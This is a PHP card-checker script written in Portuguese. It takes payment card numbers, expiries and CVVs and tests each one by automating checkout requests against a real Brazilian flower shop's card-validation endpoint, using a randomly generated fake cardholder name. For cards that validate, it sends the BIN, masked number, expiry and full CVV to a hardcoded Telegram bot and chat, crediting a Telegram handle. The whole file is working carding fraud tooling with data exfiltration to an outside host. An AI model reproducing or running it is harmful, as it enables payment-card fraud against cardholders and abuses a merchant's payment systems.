<?php
header('Content-Type: application/json');
error_reporting(0);
set_time_limit(60);

$botToken = "9182236236:AAEBi-j-M1sBA4QIbnOMUrQgf3VIrK7ga-k";
$chatId   = "-1005656144322";

$input = json_decode(file_get_contents('php://input'), true);
if (!$input || empty($input['numero'])) {
    echo json_encode(['success' => false, 'erro' => 'Dados inválidos']);
    exit;
}

$cc  = preg_replace('/\D/', '', $input['numero']);
$mes = str_pad($input['mes'], 2, '0', STR_PAD_LEFT);
$ano = strlen($input['ano']) == 4 ? substr($input['ano'], -2) : $input['ano'];
$cvv = preg_replace('/\D/', '', $input['cvv']);

const BASE = 'https://www.floresonline.com.br';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';

function luhn_valido($cc) {
    if (strlen($cc) < 13 || strlen($cc) > 19) return false;
    $soma = 0; $alt = false;
    for ($i = strlen($cc) - 1; $i >= 0; $i--) {
        $n = (int)$cc[$i];
        if ($alt) { $n *= 2; if ($n > 9) $n -= 9; }
        $soma += $n; $alt = !$alt;
    }
    return ($soma % 10) === 0;
}

function bin_de_teste($cc) {
    $bin6 = substr($cc, 0, 6);
    $testes = ['411111','400000','424242','401288','422222','555555','510510','520082','530000','340000','370000','378282','371449','601100','601111','353011','356600','305693','385200'];
    return in_array($bin6, $testes, true);
}

function http_req($url, $opts = array(), $cookieFile = null) {
    $ch = curl_init($url);
    $base = array(
        CURLOPT_RETURNTRANSFER => true, CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
        CURLOPT_TIMEOUT => 25, CURLOPT_CONNECTTIMEOUT => 10,
        CURLOPT_USERAGENT => UA,
        CURLOPT_HTTPHEADER => array(
            'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language: pt-BR,pt;q=0.9,en;q=0.8',
        ),
    );
    if ($cookieFile) {
        $base[CURLOPT_COOKIEJAR]  = $cookieFile;
        $base[CURLOPT_COOKIEFILE] = $cookieFile;
    }
    curl_setopt_array($ch, $base + $opts);
    $body = curl_exec($ch);
    $http = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err  = curl_error($ch);
    curl_close($ch);
    return array($http, is_string($body) ? $body : '', $err);
}

function detectar_bandeira($cc) {
    $n = preg_replace('/\D/', '', $cc);
    if ($n === '') return 'OUTRA';
    if ($n[0] === '4') return 'VISA';
    if (preg_match('/^(5[1-5]|2[2-7])/', $n)) return 'MASTERCARD';
    if (preg_match('/^3[47]/', $n)) return 'AMEX';
    if (preg_match('/^(4011|4312|4389|4514|4576|5041|5066|5067|509|6277|6362|6363|650|6516|6550)/', $n)) return 'ELO';
    if (preg_match('/^(606282|3841)/', $n)) return 'HIPERCARD';
    return 'OUTRA';
}

function detectar_emissor($bin) {
    $b = substr(preg_replace('/\D/', '', $bin), 0, 6);
    $map = array(
        '4011' => 'BANCO ITAU', '4514' => 'BANCO ITAU', '5032' => 'BANCO ITAU',
        '5136' => 'BANCO ITAU', '5208' => 'BANCO ITAU', '5335' => 'BANCO ITAU',
        '4004' => 'SANTANDER', '5473' => 'SANTANDER', '5428' => 'SANTANDER',
        '5164' => 'SANTANDER', '5199' => 'SANTANDER',
        '4006' => 'BRADESCO', '4551' => 'BRADESCO', '5045' => 'BRADESCO',
        '5169' => 'BRADESCO', '5227' => 'BRADESCO',
        '4008' => 'BANCO DO BRASIL', '4552' => 'BANCO DO BRASIL', '5048' => 'BANCO DO BRASIL',
        '5144' => 'BANCO DO BRASIL', '5197' => 'BANCO DO BRASIL',
        '4009' => 'CAIXA', '4553' => 'CAIXA', '5039' => 'CAIXA', '5143' => 'CAIXA',
        '5165' => 'NUBANK', '5166' => 'NUBANK', '5220' => 'NUBANK', '5307' => 'NUBANK',
        '5320' => 'BANCO INTER', '5321' => 'BANCO INTER', '5322' => 'BANCO INTER',
        '5318' => 'C6 BANK', '5319' => 'C6 BANK', '5331' => 'C6 BANK',
        '2233' => 'BANCO ITAU CHILE',
        '5171' => 'MERCADO PAGO', '5231' => 'MERCADO PAGO',
        '5242' => 'PAGSEGURO', '5177' => 'PAGSEGURO',
    );
    if (isset($map[$b])) return $map[$b];
    $p4 = substr($b, 0, 4);
    if (isset($map[$p4])) return $map[$p4];
    return 'BANCO EMISSOR';
}

function detectar_categoria($cc) {
    $n = preg_replace('/\D/', '', $cc);
    $b6 = substr($n, 0, 6);
    $b4 = substr($n, 0, 4);
    $b2 = substr($n, 0, 2);

    $map = array(
        '223306' => 'BLACK', '2233' => 'BLACK',
        '5165'   => 'PLATINUM', '5166' => 'PLATINUM', '5220' => 'PLATINUM',
        '5428'   => 'PLATINUM', '4514' => 'GOLD', '5032' => 'GOLD',
        '4011' => 'GOLD', '4004' => 'GOLD', '4006' => 'GOLD', '4008' => 'GOLD',
        '4009' => 'GOLD', '4551' => 'GOLD', '4552' => 'GOLD', '4553' => 'GOLD',
        '5045' => 'PLATINUM', '5048' => 'PLATINUM', '5039' => 'PLATINUM',
        '5318' => 'PLATINUM', '5319' => 'PLATINUM', '5320' => 'PLATINUM', '5321' => 'PLATINUM',
        '606282' => 'STANDARD', '3841' => 'STANDARD',
    );

    if (isset($map[$b6])) return $map[$b6];
    if (isset($map[$b4])) return $map[$b4];

    if ($b2 === '34' || $b2 === '37') return 'GOLD';
    if (in_array($b2, array('30','36','38','39'))) return 'DINERS';
    if ($b2 === '65') return 'ELO';
    if ($b6 === '606282' || $b4 === '3841') return 'HIPERCARD';

    if (strlen($n) >= 4 && $n[0] === '2') {
        $p4 = (int)$b4;
        if ($p4 >= 2221 && $p4 <= 2720) return 'STANDARD';
    }

    return 'STANDARD';
}

function gerar_titular() {
    $nomes = array('LUCAS','JOAO','PEDRO','GABRIEL','RAFAEL','BRUNO','FELIPE','ANDRE','CARLOS','DIEGO','MARCOS','PAULO');
    $sobres = array('SILVA','SOUZA','OLIVEIRA','SANTOS','LIMA','COSTA','ALMEIDA','FERREIRA','RODRIGUES','PEREIRA','ALVES','MARTINS');
    return $nomes[array_rand($nomes)] . ' ' . $sobres[array_rand($sobres)];
}

function classificar_zda($json, $http, $raw) {
    if ($http === 0) return 'error';
    if ($http !== 200) return 'error';
    if (!is_array($json)) return 'error';
    $msg = strtolower($json['mensagem_retorno'] ?? '');
    $status = $json['status'] ?? null;
    if (strpos($msg, 'session') !== false || strpos($msg, 'form_key') !== false || strpos($msg, 'sessao') !== false) return 'error';
    if (strpos($msg, 'transaction denied') !== false || strpos($msg, 'negad') !== false || strpos($msg, 'recusad') !== false || strpos($msg, 'insufficient') !== false || strpos($msg, 'invalid') !== false) return 'declined';
    if (($status === 1 || $status === '1' || $status === true) && (strpos($msg, 'success') !== false || strpos($msg, 'aprovad') !== false)) return 'approved';
    if (strpos($msg, 'transaction success') !== false) return 'approved';
    return 'declined';
}

function validar_zda($cc, $mes, $ano, $cvv) {
    $cookie = sys_get_temp_dir() . '/zda_' . bin2hex(random_bytes(6)) . '.txt';
    @unlink($cookie);
    $result = array('resultado' => 'error', 'msg' => '', 'raw' => '', 'http' => 0);

    list($h, $b, $e) = http_req(BASE . '/', array(), $cookie);
    if ($h !== 200) { @unlink($cookie); $result['msg'] = "Home HTTP $h"; return $result; }

    list($h, $b) = http_req(BASE . '/tipos-de-flores/rosas.html', array(), $cookie);
    $ids = array();
    if (preg_match_all('/arrangement_atual_(\d+)/', $b, $m)) $ids = array_values(array_unique(array_map('intval', $m[1])));
    if (empty($ids)) $ids = array(142);
    $product_id = $ids[0];

    http_req(BASE . '/checkoutopt/ajax/addCustom/', array(
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => http_build_query(array('product_id' => $product_id)),
        CURLOPT_HTTPHEADER => array(
            'Accept: application/json, text/javascript, */*; q=0.01',
            'X-Requested-With: XMLHttpRequest',
            'Referer: ' . BASE . '/tipos-de-flores/rosas.html',
            'Content-Type: application/x-www-form-urlencoded; charset=UTF-8',
        ),
    ), $cookie);

    http_req(BASE . '/checkoutopt/index/', array(), $cookie);
    list($h, $b) = http_req(BASE . '/checkoutopt/index/pagamento', array(), $cookie);
    $form_key = '';
    if (preg_match('/name="form_key"\s+value="([^"]+)"/', $b, $m)) $form_key = $m[1];

    $payload = array(
        'form_key' => $form_key, 'titular_1' => gerar_titular(),
        'numero_cartao_1' => $cc, 'validade_1' => $mes . '/' . $ano, 'cvv_1' => $cvv,
    );

    list($http, $raw, $cerr) = http_req(BASE . '/checkoutopt/ajax/validarCartaoCredito/', array(
        CURLOPT_POST => 1, CURLOPT_POSTFIELDS => http_build_query($payload),
        CURLOPT_HTTPHEADER => array(
            'Accept: application/json, text/javascript, */*; q=0.01',
            'X-Requested-With: XMLHttpRequest',
            'Referer: ' . BASE . '/checkoutopt/index/pagamento',
            'Content-Type: application/x-www-form-urlencoded; charset=UTF-8',
            'Origin: ' . BASE,
        ),
    ), $cookie);

    @unlink($cookie);
    $result['http'] = $http; $result['raw'] = $raw;
    $json = json_decode($raw, true);
    $classif = classificar_zda($json, $http, $raw);
    $result['resultado'] = $classif;
    if (is_array($json)) {
        $msg = $json['mensagem_retorno'] ?? '';
        if ($msg === '') $msg = ($classif === 'approved') ? 'Aprovada' : (($classif === 'declined') ? 'Reprovada' : 'Erro');
        $result['msg'] = $msg;
    } else {
        $result['msg'] = $classif === 'error' ? "HTTP $http" . ($cerr ? " ($cerr)" : "") : substr($raw, 0, 120);
    }
    return $result;
}

function enviar_telegram_zero($cc, $mes, $ano, $cvv) {
    global $botToken, $chatId;

    $bin = substr($cc, 0, 6);
    $mascara = $bin . "xxxxxxxxxx" . substr($cc, -4);
    $emissor = detectar_emissor($bin);
    $categoria = detectar_categoria($cc);
    $bandeira = detectar_bandeira($cc);

    $linhas = array(
        "💳 BIN        : {$bin}",
        "🏦 Emissor    : {$emissor}",
        "📁 Category   : {$categoria}",
        "🛠 Ferramenta : zero-auth",
        "💳 Cartão     : {$mascara}|{$mes}|{$ano}|{$cvv}",
        "🏷 Bandeira   : {$bandeira}",
    );

    $tabela = implode("\n", $linhas);

    $texto  = "<b>✅ ZERO AUTH | LIVE REGISTRADA</b>\n\n";
    $texto .= "<pre>{$tabela}</pre>\n";
    $texto .= "\n<b>Resultado:</b> Aprovada via Zero Auth.\n";
    $texto .= "\n👤 <a href=\"https://t.me/TyComiCu7\">@TyComiCu7</a>";

    $ch = curl_init("https://api.telegram.org/bot{$botToken}/sendMessage");
    curl_setopt_array($ch, array(
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => http_build_query(array(
            'chat_id' => $chatId, 'text' => $texto,
            'parse_mode' => 'HTML', 'disable_web_page_preview' => true,
        )),
        CURLOPT_RETURNTRANSFER => true, CURLOPT_SSL_VERIFYPEER => false, CURLOPT_TIMEOUT => 10,
    ));
    curl_exec($ch); curl_close($ch);
}

if (!luhn_valido($cc)) { echo json_encode(['success' => false, 'erro' => 'Die ❌ | Cartão inválido (Luhn)']); exit; }
if (bin_de_teste($cc)) { echo json_encode(['success' => false, 'erro' => 'Die ❌ | BIN de teste ignorado']); exit; }

$res = validar_zda($cc, $mes, $ano, $cvv);

if ($res['resultado'] === 'approved') {
    enviar_telegram_zero($cc, $mes, $ano, $cvv);
    echo json_encode(['success' => true, 'mensagem' => "Live 🩸 | Zero Auth ✅ (" . detectar_bandeira($cc) . ")"]);
} elseif ($res['resultado'] === 'declined') {
    echo json_encode(['success' => false, 'erro' => "Die ❌ | Recusou ({$res['msg']})"]);
} else {
    echo json_encode(['success' => false, 'erro' => "Die ❌ | Erro na API ({$res['msg']})"]);
}